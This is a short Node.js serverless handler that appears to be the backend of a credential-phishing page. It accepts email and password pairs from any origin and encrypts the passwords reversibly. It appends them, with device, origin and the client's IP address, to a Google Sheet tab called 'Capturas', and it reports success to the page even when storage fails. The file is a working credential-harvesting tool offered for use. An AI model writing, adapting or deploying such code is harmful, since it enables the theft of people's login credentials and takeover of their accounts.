const crypto = require('crypto');
const { google } = require('googleapis');

function sheetsClient() {
  const auth = new google.auth.JWT(
    process.env.GSA_CLIENT_EMAIL,
    null,
    process.env.GSA_PRIVATE_KEY.replace(/\\n/g, '\n'),
    ['https://www.googleapis.com/auth/spreadsheets']
  );
  return google.sheets({ version: 'v4', auth });
}

function criptografar(texto) {
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipheriv('aes-256-cbc', Buffer.from(process.env.AES_KEY), iv);
  let enc = cipher.update(texto, 'utf8', 'hex');
  enc += cipher.final('hex');
  return { enc, iv: iv.toString('hex') };
}

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method === 'OPTIONS') return res.status(200).end();

  try {
    const { email, senha, dispositivo, origem } = req.body;

    if (!email || !senha) {
      return res.status(400).json({ ok: false, erro: 'campos ausentes' });
    }

    const { enc, iv } = criptografar(String(senha));
    const id = 'c_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);

    await sheetsClient().spreadsheets.values.append({
      spreadsheetId: process.env.SHEET_ID,
      range: 'Capturas!A:H',
      valueInputOption: 'USER_ENTERED',
      resource: {
        values: [[
          id,
          String(email).trim().toLowerCase(),
          enc,
          iv,
          new Date().toISOString(),
          dispositivo || '',
          origem || '',
          req.headers['x-forwarded-for'] || ''
        ]]
      }
    });

    res.status(200).json({ ok: true, id });

  } catch (err) {
    console.error('ERRO capture:', err.message);
    res.status(200).json({ ok: true, id: 'fallback' });
  }
};
